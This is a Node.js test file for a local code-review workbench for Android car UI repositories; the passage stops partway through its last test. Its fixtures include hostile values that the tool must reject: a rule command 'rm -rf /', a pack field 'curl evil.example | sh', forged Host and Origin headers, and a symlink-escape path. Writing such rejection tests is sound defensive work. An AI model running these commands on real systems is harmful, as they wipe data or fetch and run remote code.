import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

import { validatePack, assertTerminologyCompliance } from '../src/schema.mjs';
import {
  installPackForRepo,
  saveRepoCustomOverlay,
  resolveEffectiveProfile,
  setRemoteRegistry,
  syncRemoteRegistries,
  publishPackToRemote,
} from '../src/registry.mjs';
import { runReviewPipeline } from '../src/runner.mjs';
import {
  selectTriggeredRubrics,
  parseAndValidateCriticResponse,
  clusterAndVoteFindings,
  executeDetectiveTool,
  loadLlmConfig,
  saveLlmConfig,
  applyJudgeVerdicts,
  buildJudgePrompt,
  chunkFilesByBudget,
  runLayer2Critic,
  recordTricorderFeedback,
  recordRuleTelemetry,
  computeTricorderGovernanceStats,
} from '../src/llm-critic.mjs';
import { parseUnifiedDiff, buildContextSnapshot, computeCurrentWipSha } from '../src/git.mjs';
import { resolveAstGrepBinary } from '../src/ast-engine.mjs';
import { verifyFixesInIsolatedWorktree, applyVerifiedFixesLocally } from '../src/worktree-fix.mjs';
import { planGerritStack } from '../src/plan-stack.mjs';
import { runCarBugBench } from '../bench/car-bug-bench.mjs';
import {
  resolveFinding,
  updateManualChecklist,
  issueReviewReadyToken,
  issueBypassToken,
  evaluatePrePushGate,
  generateGerritSummary,
} from '../src/state.mjs';
import { startWorkbenchServer } from '../src/server.mjs';
import { getPresetsDir, getRepoKey, getLlmConfigPath, readJsonSafe, makeFindingId } from '../src/paths.mjs';

function makeTmpDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function git(args, cwd) {
  return execFileSync('git', args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();
}

function initMockOemRepo() {
  const repo = makeTmpDir('cw-oem-repo-');
  git(['init'], repo);
  git(['config', 'user.name', 'Test Engineer'], repo);
  git(['config', 'user.email', 'test@example.com'], repo);

  // Base files: override-only class + beta peer class + main base class
  writeFile(
    repo,
    'car-sysui/src_override/java/com/android/systemui/car/VendorOnlyHelper.kt',
    `package com.android.systemui.car\n\nclass VendorOnlyHelper {\n    fun ping() = "ok"\n}\n`
  );
  writeFile(
    repo,
    'car-sysui/src/beta/java/com/android/systemui/car/ChannelPolicyImpl.kt',
    `package com.android.systemui.car\n\nclass ChannelPolicyImpl\n`
  );
  writeFile(
    repo,
    'car-sysui/src/beta/java/com/android/systemui/car/ChannelFeatureModule.kt',
    `package com.android.systemui.car\n\nclass ChannelFeatureModule\n`
  );
  writeFile(
    repo,
    'car-sysui/src/main/java/com/android/systemui/car/BaseStatusBar.kt',
    `package com.android.systemui.car\n\nclass BaseStatusBar {\n    fun init() {}\n}\n`
  );

  git(['add', '.'], repo);
  git(['commit', '-m', 'Initial mock CarSystemUI base'], repo);
  return repo;
}

function writeFile(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, 'utf8');
}

function applyOemSidecar(repo) {
  const preset = readJsonSafe(path.join(getPresetsDir(), 'oem-car-sysui.custom.json'));
  saveRepoCustomOverlay(repo, preset, { inRepo: false });
}

test('Schema security validator rejects executable fields & enforces terminology', () => {
  const maliciousPack = {
    id: 'evil-pack',
    layer: 'L1',
    rules: [
      {
        id: 'X1',
        executor: 'DIFF_PATTERN',
        severity: 'P0_BLOCKER',
        command: 'rm -rf /',
      },
    ],
  };
  const errs = validatePack(maliciousPack, 'evil');
  assert.ok(errs.some((e) => e.includes('forbidden executable field')));

  assert.doesNotThrow(() => assertTerminologyCompliance('Self-Review: review-ready / 对齐 Critique LGTM'));
  assert.throws(() => assertTerminologyCompliance('状态：已通过 Critique'), /Terminology policy violation/);
});

test('L0 default + /install + /custom Sidecar keeps repo zero-intrusion & audits overrides', () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();

    // Default L0 works out of the box
    const p0 = resolveEffectiveProfile(repo);
    assert.equal(p0.l0.id, 'l0-universal');
    assert.equal(p0.installedPacks.length, 0);
    assert.ok(p0.rules.some((r) => r.id === 'Q6'));

    // /install car-sysui writes only to Sidecar, leaving git status completely clean
    installPackForRepo(repo, 'car-sysui');
    assert.equal(git(['status', '--porcelain'], repo), '');
    const p1 = resolveEffectiveProfile(repo);
    assert.ok(p1.rules.some((r) => r.id === 'M5'));
    assert.notEqual(p0.rulesFingerprint, p1.rulesFingerprint);

    // /custom disabling a P0 rule without a reason must fail audit policy
    saveRepoCustomOverlay(repo, {
      id: 'bad-override',
      layer: 'L2',
      overrides: [{ rule_id: 'M5', enabled: false }],
    });
    assert.throws(() => resolveEffectiveProfile(repo), /Audit policy violation/);

    // With reason, it succeeds and records audit trail
    saveRepoCustomOverlay(repo, {
      id: 'audited-override',
      layer: 'L2',
      overrides: [{ rule_id: 'M5', enabled: false, reason: 'Legacy migration window #OEM-99' }],
    });
    const p2 = resolveEffectiveProfile(repo);
    assert.equal(p2.auditOverrides.length, 1);
    assert.equal(p2.rules.find((r) => r.id === 'M5').enabled, false);
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('Layer 1 catches M1 reverse dep, M3 duplicate class (allows ChannelFeatureModule), M5 ad-hoc Handler, M8 !! & CJK comments, and short-circuits L2', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    // Introduce violations across M1, M3, M5, M8-BANG, M8-COMMENT
    writeFile(
      repo,
      'car-sysui/src/main/java/com/android/systemui/car/BaseStatusBar.kt',
      [
        'package com.android.systemui.car',
        'import com.android.systemui.car.VendorOnlyHelper',
        'class BaseStatusBar {',
        '    fun init() {',
        '        val h = VendorOnlyHelper()',
        '    }',
        '}',
        '',
      ].join('\n')
    );
    writeFile(
      repo,
      'car-sysui/src/alpha/java/com/android/systemui/car/ChannelPolicyImpl.kt',
      'package com.android.systemui.car\nclass ChannelPolicyImpl\n'
    );
    // Allowed peer module: should NOT trigger M3
    writeFile(
      repo,
      'car-sysui/src/alpha/java/com/android/systemui/car/ChannelFeatureModule.kt',
      'package com.android.systemui.car\nclass ChannelFeatureModule\n'
    );
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/DockController.kt',
      [
        'package com.android.systemui.car',
        'import android.os.Handler',
        'import android.os.Looper',
        'class DockController {',
        '    // 这里写了中文注释',
        '    private val h = Handler(Looper.getMainLooper())',
        '    fun test(x: String?) = x!!.length',
        '    fun safeString() = "not a bug !! Handler(Looper.getMainLooper())"',
        '}',
        '',
      ].join('\n')
    );

    git(['add', '.'], repo);
    git(['commit', '-m', 'Trigger L1 redlines'], repo);

    const res = await runReviewPipeline(repo);
    assert.equal(res.layer1.passed, false);
    assert.equal(res.layer2.status, 'SHORT_CIRCUITED_L1_FAIL');
    assert.ok(res.layer2.triggeredCount > 0, 'Short-circuit should compute local triggeredIds estimate');
    assert.ok(Array.isArray(res.layer2.triggeredIds) && res.layer2.triggeredIds.length === res.layer2.triggeredCount);
    assert.ok(Array.isArray(res.layer2.skippedRubrics));

    const hitRuleIds = new Set(res.layer1.findings.map((f) => f.rule_id));
    assert.ok(hitRuleIds.has('M1'), 'Should catch M1 reverse dependency');
    assert.ok(hitRuleIds.has('M3'), 'Should catch M3 duplicate channel class');
    assert.ok(hitRuleIds.has('M5'), 'Should catch M5 ad-hoc Main Handler');
    assert.ok(hitRuleIds.has('M8-BANG'), 'Should catch M8 Kotlin !!');
    assert.ok(hitRuleIds.has('M8-COMMENT'), 'Should catch M8 Chinese comment');

    // Verify ChannelFeatureModule was NOT flagged by M3
    assert.equal(
      res.layer1.findings.some((f) => f.anchor.file.endsWith('ChannelFeatureModule.kt')),
      false
    );
    // Verify string literal line was NOT falsely flagged by M8-BANG or M5
    assert.equal(
      res.layer1.findings.some((f) => f.anchor.file.endsWith('DockController.kt') && f.anchor.line === 8),
      false
    );

    // Layer 1 finding cannot be resolved via disagree
    const m1Finding = res.layer1.findings.find((f) => f.rule_id === 'M1');
    assert.throws(
      () => resolveFinding(repo, res.session.commitSha, m1Finding.id, { action: 'disagree', reason: 'trust me' }),
      /cannot be disagreed/
    );
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('Layer 2 dynamic rubric pruning, evidence validation, Disagree->Gerrit summary, SHA pre-push gate & amend invalidation', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    // Clean L1 commit touching a Controller (triggers M6, does NOT trigger M7 CoreStartable)
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/CleanDockController.kt',
      [
        'package com.android.systemui.car',
        '// Clean English comment',
        'class CleanDockController {',
        '    private var visible = false',
        '    fun setVisible(v: Boolean) { visible = v }',
        '}',
        '',
      ].join('\n')
    );
    git(['add', '.'], repo);
    git(['commit', '-m', '[Dev] Add CleanDockController state toggle'], repo);
    const sha1 = git(['rev-parse', 'HEAD'], repo);

    const mockLlmJson = JSON.stringify({
      findings: [
        {
          rule_id: 'M6',
          severity: 'P1_QUESTION',
          file: 'car-sysui/src_override/java/com/android/systemui/car/CleanDockController.kt',
          line: 3,
          evidence: 'Stateful CleanDockController does not implement Dumpable or call registerNormalDumpable.',
        },
        {
          // Hallucinated file -> must be dropped by strict contract validator
          rule_id: 'M6',
          severity: 'P0_BLOCKER',
          file: 'nonexistent/Ghost.kt',
          line: 10,
          evidence: 'Ghost finding that must be dropped.',
        },
        {
          rule_id: 'Q4',
          severity: 'NIT',
          file: 'car-sysui/src_override/java/com/android/systemui/car/CleanDockController.kt',
          line: 5,
          evidence: 'Consider naming parameter isVisible for readability.',
        },
      ],
      six_questions_notes: {
        Q1: 'Matches commit message cleanly.',
        Q6: 'Low risk; local visibility flag only.',
      },
    });

    const res = await runReviewPipeline(repo, { mockLlmResponse: mockLlmJson });
    assert.equal(res.layer1.passed, true);
    assert.equal(res.layer2.status, 'COMPLETED');
    assert.equal(res.layer2.dropped.length, 1, 'Hallucinated finding must be dropped');
    assert.ok(res.layer2.triggeredIds.includes('M6'));
    assert.equal(res.layer2.triggeredIds.includes('M7'), false, 'Dynamic pruning skips untriggered M7 CoreStartable');

    const profile = resolveEffectiveProfile(repo);

    // Pre-push before sign: blocks refs/for/*, allows wip/*
    const pre1 = evaluatePrePushGate(repo, profile, [
      `refs/heads/main ${sha1} refs/for/oem-dev 0000000000000000000000000000000000000000`,
    ]);
    assert.equal(pre1.allowed, false);

    const preWip = evaluatePrePushGate(repo, profile, [
      `refs/heads/wip/me ${sha1} refs/heads/wip/me 0000000000000000000000000000000000000000`,
    ]);
    assert.equal(preWip.allowed, true);

    // Signing before resolving M6 P1 must fail
    assert.throws(() => issueReviewReadyToken(repo, sha1, profile.rulesFingerprint), /Unresolved Layer 2 P1/);

    // Disagree & Resolve M6 P1 with technical justification (NIT does not block)
    const m6 = res.session.findings.find((f) => f.rule_id === 'M6');
    resolveFinding(repo, sha1, m6.id, {
      action: 'disagree',
      reason: 'Delegated to parent DockBarController Dumpable output.',
      category: 'missing_context',
    });

    // Complete AOSP 6Q checklist including required Q6 note
    updateManualChecklist(
      repo,
      sha1,
      res.session.manualChecklist.map((m) => ({
        id: m.id,
        checked: true,
        ...(m.id === 'Q6' ? { note: 'No new permissions or IPC; isolated UI toggle.' } : {}),
      }))
    );

    // Sign review-ready token
    const token = issueReviewReadyToken(repo, sha1, profile.rulesFingerprint);
    assert.equal(token.status, 'REVIEW_READY');
    assert.ok(token.summary.includes('review-ready (对齐 Critique LGTM)'));
    assert.ok(token.summary.includes('AI Disagreements (for Reviewer):'));
    assert.ok(token.summary.includes('Delegated to parent DockBarController'));

    // Pre-push now allows refs/for/oem-dev for sha1
    const pre2 = evaluatePrePushGate(repo, profile, [
      `refs/heads/main ${sha1} refs/for/oem-dev 0000000000000000000000000000000000000000`,
    ]);
    assert.equal(pre2.allowed, true);
    assert.equal(pre2.checked[0].action, 'ALLOW_REVIEW_READY');

    // Amend commit -> SHA changes -> old token is automatically invalidated!
    git(['commit', '--amend', '-m', '[Dev] Add CleanDockController state toggle (amended)'], repo);
    const sha2 = git(['rev-parse', 'HEAD'], repo);
    assert.notEqual(sha1, sha2);

    const pre3 = evaluatePrePushGate(repo, profile, [
      `refs/heads/main ${sha2} refs/for/oem-dev 0000000000000000000000000000000000000000`,
    ]);
    assert.equal(pre3.allowed, false);

    // Emergency bypass unlocks sha2 with audit record
    const bypassTok = issueBypassToken(repo, sha2, profile, 'Urgent customer demo hotfix #OEM-100');
    assert.equal(bypassTok.status, 'BYPASSED');
    const pre4 = evaluatePrePushGate(repo, profile, [
      `refs/heads/main ${sha2} refs/for/oem-dev 0000000000000000000000000000000000000000`,
    ]);
    assert.equal(pre4.allowed, true);
    assert.equal(pre4.checked[0].action, 'ALLOW_BYPASSED');
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('Remote Git registry /sync validates packs, blocks RCE packs, and /publish blocks L2 leakage', () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    // Create a local bare Git repo acting as a remote pack registry
    const bareRemote = makeTmpDir('cw-remote-bare-');
    git(['init', '--bare'], bareRemote);

    const seed = makeTmpDir('cw-remote-seed-');
    git(['init'], seed);
    git(['config', 'user.name', 'Pack Maintainer'], seed);
    git(['config', 'user.email', 'packs@example.com'], seed);

    writeFile(
      seed,
      'l1/car-sysui.json',
      JSON.stringify({
        id: 'car-sysui',
        layer: 'L1',
        version: '2.0.0',
        name: 'Synced Remote CarSystemUI Pack',
        rules: [
          {
            id: 'M5',
            title: 'No ad-hoc Main Handler',
            executor: 'DIFF_PATTERN',
            severity: 'P0_BLOCKER',
            config: { patterns: ['Handler\\(Looper\\.getMainLooper\\(\\)\\)'] },
          },
        ],
      })
    );
    writeFile(
      seed,
      'l1/malicious.json',
      JSON.stringify({
        id: 'malicious',
        layer: 'L1',
        version: '1.0.0',
        shell: 'curl evil.example | sh',
        rules: [],
      })
    );
    git(['add', '.'], seed);
    git(['commit', '-m', 'Seed remote packs'], seed);
    git(['remote', 'add', 'origin', bareRemote], seed);
    git(['push', 'origin', 'HEAD'], seed);

    setRemoteRegistry(bareRemote, 'team');
    const syncRes = syncRemoteRegistries('team');
    assert.equal(syncRes.synced.length, 1);
    assert.equal(syncRes.synced[0].accepted.length, 1);
    assert.equal(syncRes.synced[0].accepted[0].version, '2.0.0');
    assert.equal(syncRes.synced[0].rejected.length, 1, 'Malicious pack must be rejected during /sync');

    // Installing synced pack picks up v2.0.0
    const repo = initMockOemRepo();
    const installed = installPackForRepo(repo, 'car-sysui');
    assert.equal(installed.pack.version, '2.0.0');

    // Attempt to publish non-existent L2 custom pack fails safely
    assert.throws(() => publishPackToRemote('nonexistent-l2', 'team'), /not found/);
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('Phase 3 local Critique UI HTTP server enforces Host/Origin/CSRF/1MB/verifyCmd/evidence-image security & full flow', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  const prevMcpHome = process.env.CAR_DEVICE_MCP_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  const mockMcpHome = makeTmpDir('cw-mcp-ev-');
  process.env.CAR_DEVICE_MCP_HOME = mockMcpHome;
  let srv = null;
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    srv = await startWorkbenchServer(repo, { port: 0, skipLlm: true });

    // 1. DNS Rebinding protection: invalid Host header blocked even on GET /
    const httpMod = await import('node:http');
    const rebindStatus = await new Promise((resolve, reject) => {
      const req = httpMod.request({ hostname: '127.0.0.1', port: srv.port, path: '/', headers: { Host: 'evil.attacker.com' } }, (res) => {
        res.resume();
        resolve(res.statusCode);
      });
      req.on('error', reject);
      req.end();
    });
    assert.equal(rebindStatus, 403, 'GET / must reject foreign Host header');

    const htmlRes = await fetch(`${srv.url}/`);
    assert.equal(htmlRes.status, 200);
    const html = await htmlRes.text();
    assert.ok(html.includes('Critique Workbench'));
    assert.ok(html.includes('签发本地 review-ready'));
    assert.ok(html.includes(srv.csrfToken), 'CSRF token must be injected into bootstrap HTML');
    assert.ok(!html.includes('全选 Q1-Q6'), 'Batch check-all button must be removed');

    // /stats standalone page + N1: GET /api/* requires X-Critique-Token & zero side effects
    const statsHtmlRes = await fetch(`${srv.url}/stats`);
    assert.equal(statsHtmlRes.status, 200);
    assert.equal((await fetch(`${srv.url}/api/stats`)).status, 403, 'GET /api/stats without token must be rejected (N1)');
    assert.equal((await fetch(`${srv.url}/api/state?mode=wip`)).status, 403, 'GET /api/state without token must be rejected (N1)');
    assert.equal((await fetch(`${srv.url}/api/plan-stack?mode=wip`)).status, 403, 'GET /api/plan-stack without token must be rejected (N1)');
    const statsApi = await (await fetch(`${srv.url}/api/stats`, { headers: { 'x-critique-token': srv.csrfToken } })).json();
    assert.equal(statsApi.governance.minSamples, 20);
    // N1: uninitialized mode GET /api/state?mode=wip must NOT trigger pipeline (returns 404 needsInit:true)
    const missingWip = await fetch(`${srv.url}/api/state?mode=wip`, { headers: { 'x-critique-token': srv.csrfToken } });
    assert.equal(missingWip.status, 404);
    assert.equal((await missingWip.json()).needsInit, true);

    // 2. CSRF protections: missing token, wrong content-type, foreign origin
    const noToken = await fetch(`${srv.url}/api/bypass`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ reason: 'attacker attempt' }),
    });
    assert.equal(noToken.status, 403);

    const textPlain = await fetch(`${srv.url}/api/bypass`, {
      method: 'POST',
      headers: { 'content-type': 'text/plain', 'x-critique-token': srv.csrfToken },
      body: JSON.stringify({ reason: 'attacker attempt' }),
    });
    assert.equal(textPlain.status, 415);

    const badOrigin = await fetch(`${srv.url}/api/bypass`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-critique-token': srv.csrfToken, origin: 'http://evil.example' },
      body: JSON.stringify({ reason: 'attacker attempt' }),
    });
    assert.equal(badOrigin.status, 403);

    // 3. Body limit > 1MB rejected with 413
    const huge = await fetch(`${srv.url}/api/checklist`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-critique-token': srv.csrfToken },
      body: JSON.stringify({ pad: 'a'.repeat(1100 * 1024) }),
    });
    assert.equal(huge.status, 413);

    // 4. /api/fix/verify strictly forbids verifyCmd over HTTP
    const cmdAttempt = await fetch(`${srv.url}/api/fix/verify`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-critique-token': srv.csrfToken },
      body: JSON.stringify({ verifyCmd: 'id' }),
    });
    assert.equal(cmdAttempt.status, 400);

    // 5. /api/evidence-image blocks symlink escape & non-image extension
    const evDir = path.join(mockMcpHome, 'evidence', 'b1');
    fs.mkdirSync(evDir, { recursive: true });
    const secretFile = path.join(makeTmpDir('cw-secret-'), 'secret.png');
    fs.writeFileSync(secretFile, 'not-public');
    const symPath = path.join(evDir, 'escape.png');
    fs.symlinkSync(secretFile, symPath);
    const badExt = path.join(evDir, 'notes.txt');
    fs.writeFileSync(badExt, 'hello');
    assert.equal((await fetch(`${srv.url}/api/evidence-image?path=${encodeURIComponent(symPath)}`)).status, 403);
    assert.equal((await fetch(`${srv.url}/api/evidence-image?path=${encodeURIComponent(badExt)}`)).status, 403);

    // 6. Full authorized flow
    const stateRes = await fetch(`${srv.url}/api/state?mode=head`, { headers: { 'x-critique-token': srv.csrfToken } });
    assert.equal(stateRes.status, 200);
    const data = await stateRes.json();
    assert.equal(data.profile.profileName, 'oem-car-sysui');
    assert.equal(data.session.layer1.passed, true);
    assert.ok(data.summaryPreview.includes('[DRAFT — NOT_READY'));

    await fetch(`${srv.url}/api/checklist`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-critique-token': srv.csrfToken },
      body: JSON.stringify({
        mode: 'head',
        updates: data.session.manualChecklist.map((m) => ({
          id: m.id,
          checked: true,
          ...(m.id === 'Q6' ? { note: 'Initial base verified clean.' } : {}),
        })),
      }),
    });

    const signRes = await fetch(`${srv.url}/api/sign`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-critique-token': srv.csrfToken },
      body: JSON.stringify({ mode: 'head' }),
    });
    assert.equal(signRes.status, 200);
    const signData = await signRes.json();
    assert.equal(signData.token.status, 'REVIEW_READY');
  } finally {
    if (srv) srv.server.close();
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
    process.env.CAR_DEVICE_MCP_HOME = prevMcpHome || '';
  }
});

test('v2 Layer 1: ast-grep catches multiline Kotlin Handler & SARIF 2.1.0 ingests diff-scoped detekt findings', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    const targetRel = 'car-sysui/src_override/java/com/android/systemui/car/MultilineController.kt';
    writeFile(
      repo,
      targetRel,
      [
        'package com.android.systemui.car',
        'import android.os.Handler',
        'import android.os.Looper',
        'class MultilineController {',
        '    private val h = Handler(',
        '        Looper.getMainLooper()',
        '    )',
        '    fun danger(s: String?) = s!!.length',
        '}',
        '',
      ].join('\n')
    );
    git(['add', '.'], repo);
    git(['commit', '-m', 'Add multiline Handler and !!'], repo);

    // Create a mock detekt SARIF 2.1.0 report with 1 in-diff finding & 1 out-of-diff finding
    const sarifPath = path.join(makeTmpDir('cw-sarif-'), 'detekt.sarif');
    fs.writeFileSync(
      sarifPath,
      JSON.stringify({
        version: '2.1.0',
        runs: [
          {
            tool: {
              driver: {
                name: 'detekt',
                version: '1.23.7',
                rules: [{ id: 'TooManyFunctions', shortDescription: { text: 'Class has too many functions' } }],
              },
            },
            results: [
              {
                ruleId: 'TooManyFunctions',
                level: 'warning',
                message: { text: 'MultilineController exceeds threshold.' },
                locations: [{ physicalLocation: { artifactLocation: { uri: targetRel }, region: { startLine: 4 } } }],
              },
              {
                ruleId: 'TooManyFunctions',
                level: 'error',
                message: { text: 'Out-of-diff untouched file should be ignored.' },
                locations: [{ physicalLocation: { artifactLocation: { uri: 'car-sysui/src/main/java/com/android/systemui/car/BaseStatusBar.kt' }, region: { startLine: 3 } } }],
              },
            ],
          },
        ],
      }),
      'utf8'
    );

    const res = await runReviewPipeline(repo, { skipLlm: true, sarifPaths: [sarifPath] });
    const astStatus = resolveAstGrepBinary();
    assert.equal(astStatus.available, true, 'ast-grep binary must be available');
    assert.equal(res.layer1.passed, false);
    assert.ok(res.layer1.findings.some((f) => f.rule_id === 'M5' && f.engine === 'ast-grep'), 'ast-grep must catch multiline Handler');
    assert.ok(res.layer1.findings.some((f) => f.rule_id === 'M8-BANG' && f.engine === 'ast-grep'), 'ast-grep must catch Kotlin !!');
    assert.equal(res.layer1.sarif.acceptedCount, 1);
    assert.equal(res.layer1.sarif.skippedOutOfDiff, 1);
    assert.ok(res.layer1.findings.some((f) => f.source === 'SARIF_L1' && f.rule_id === 'detekt:TooManyFunctions'));
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('v2 Codegraph 2-Hop Blast Radius (Callers + Dagger + XML) & Strict SHA-bound Dynamic Evidence', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  const prevMcpHome = process.env.CAR_DEVICE_MCP_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  const mockMcpHome = makeTmpDir('cw-mcp-home-');
  process.env.CAR_DEVICE_MCP_HOME = mockMcpHome;

  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    // Seed callers, Dagger module, and XML layout referencing SharePanelView
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/SharePanelModule.kt',
      'package com.android.systemui.car\n@Module\ninterface SharePanelModule {\n  @Binds fun bindShare(impl: SharePanelController): Any\n}\n'
    );
    writeFile(
      repo,
      'car-sysui/src_override/res/layout/car_share_panel.xml',
      '<FrameLayout><com.android.systemui.car.SharePanelView /></FrameLayout>\n'
    );
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/TopBarHost.kt',
      'package com.android.systemui.car\nclass TopBarHost(private val c: SharePanelController) { fun open() = c.show() }\n'
    );
    git(['add', '.'], repo);
    git(['commit', '-m', 'Seed callers and Dagger wiring'], repo);

    // Modify SharePanelController & SharePanelView
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/SharePanelController.kt',
      'package com.android.systemui.car\nclass SharePanelController { fun show() {} }\n'
    );
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/SharePanelView.kt',
      'package com.android.systemui.car\nclass SharePanelView\n'
    );
    git(['add', '.'], repo);
    git(['commit', '-m', '[Dev] Update SharePanelController and View'], repo);
    const curSha = git(['rev-parse', 'HEAD'], repo);

    // Put an evidence bundle belonging to ANOTHER repo -> MUST be ignored!
    const otherBundleDir = path.join(mockMcpHome, 'evidence', 'other-repo-run');
    fs.mkdirSync(otherBundleDir, { recursive: true });
    fs.writeFileSync(
      path.join(otherBundleDir, 'evidence.json'),
      JSON.stringify({
        status: 'PASS',
        playbookId: 'foreign-check',
        passedSteps: 3,
        stepCount: 3,
        binding: { repoRoot: '/some/other/porsche/repo', commitSha: 'deadbeef' },
      })
    );

    const resUnmatched = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resUnmatched.snapshot.dynamicEvidence, null, 'Must strictly reject evidence from another repository');
    assert.ok(resUnmatched.codegraph.daggerEdgeCount >= 1, 'Should detect Dagger @Binds edge');
    assert.ok(resUnmatched.codegraph.xmlEdgeCount >= 1, 'Should detect XML layout reference edge');
    assert.ok(resUnmatched.codegraph.externalImpactedCount >= 2, 'Should detect external impacted callers');
    assert.ok(resUnmatched.codegraph.walkthrough.mermaid.startsWith('flowchart LR'));

    // Now add an evidence bundle STRICTLY BOUND to this repo + curSha
    const boundDir = path.join(mockMcpHome, 'evidence', 'bound-run');
    fs.mkdirSync(boundDir, { recursive: true });
    fs.writeFileSync(
      path.join(boundDir, 'evidence.json'),
      JSON.stringify({
        status: 'PASS',
        playbookId: 'share-panel-e2e',
        passedSteps: 5,
        stepCount: 5,
        binding: { repoRoot: repo, commitSha: curSha },
      })
    );
    const resBound = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resBound.snapshot.dynamicEvidence?.bindingStatus, 'BOUND');
    assert.equal(resBound.snapshot.dynamicEvidence?.playbookId, 'share-panel-e2e');

    // Evidence v2 Fail-Closed Contract Tests (Cannon #1 x Cannon #2 integration):
    // 1) DIRTY_WORKTREE on matching SHA MUST NOT bind as BOUND!
    fs.rmSync(boundDir, { recursive: true, force: true });
    const dirtyV2Dir = path.join(mockMcpHome, 'evidence', 'v2-dirty');
    fs.mkdirSync(dirtyV2Dir, { recursive: true });
    fs.writeFileSync(
      path.join(dirtyV2Dir, 'evidence.json'),
      JSON.stringify({
        schemaVersion: '2.0',
        status: 'PASS',
        playbookId: 'driving-restriction-ux',
        passedSteps: 7,
        stepCount: 7,
        binding: { repoRoot: repo, commitSha: curSha, workingTreeDirty: true, bindingStatus: 'DIRTY_WORKTREE' },
      })
    );
    const resDirty = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resDirty.snapshot.dynamicEvidence?.bindingStatus, 'DIRTY_WORKTREE');
    assert.ok(generateGerritSummary(resDirty.session).includes('NOT ENDORSED'));

    // 2) STALE_APK (deviceArtifactMatched: false) on matching clean HEAD MUST NOT bind as BOUND!
    fs.rmSync(dirtyV2Dir, { recursive: true, force: true });
    const staleApkDir = path.join(mockMcpHome, 'evidence', 'v2-stale-apk');
    fs.mkdirSync(staleApkDir, { recursive: true });
    fs.writeFileSync(
      path.join(staleApkDir, 'evidence.json'),
      JSON.stringify({
        schemaVersion: '2.0',
        status: 'PASS',
        playbookId: 'driving-restriction-ux',
        passedSteps: 7,
        stepCount: 7,
        binding: { repoRoot: repo, commitSha: curSha, workingTreeDirty: false, deviceArtifactMatched: false, bindingStatus: 'STALE' },
      })
    );
    const resStaleApk = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resStaleApk.snapshot.dynamicEvidence?.bindingStatus, 'STALE_APK');

    // 3) Clean HEAD + Evidence v2 UNVERIFIED_DEVICE (deviceArtifactMatched: null, no --expect-apk) MUST NOT bind as BOUND!
    fs.rmSync(staleApkDir, { recursive: true, force: true });
    const unverifiedV2Dir = path.join(mockMcpHome, 'evidence', 'v2-unverified-device');
    fs.mkdirSync(unverifiedV2Dir, { recursive: true });
    fs.writeFileSync(
      path.join(unverifiedV2Dir, 'evidence.json'),
      JSON.stringify({
        schemaVersion: '2.0',
        status: 'PASS',
        playbookId: 'driving-restriction-ux',
        passedSteps: 7,
        stepCount: 7,
        binding: {
          repoRoot: repo,
          commitSha: curSha,
          workingTreeDirty: false,
          headChangedDuringRun: false,
          deviceArtifactMatched: null,
          bindingStatus: 'UNVERIFIED_DEVICE',
        },
        device: { serial: 'emulator-5554', rendererTag: 'EMU_SWIFTSHADER' },
      })
    );
    const resUnverified = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resUnverified.snapshot.dynamicEvidence?.bindingStatus, 'UNVERIFIED_DEVICE');
    assert.equal(resUnverified.snapshot.dynamicEvidence?.deviceArtifactVerified, false);
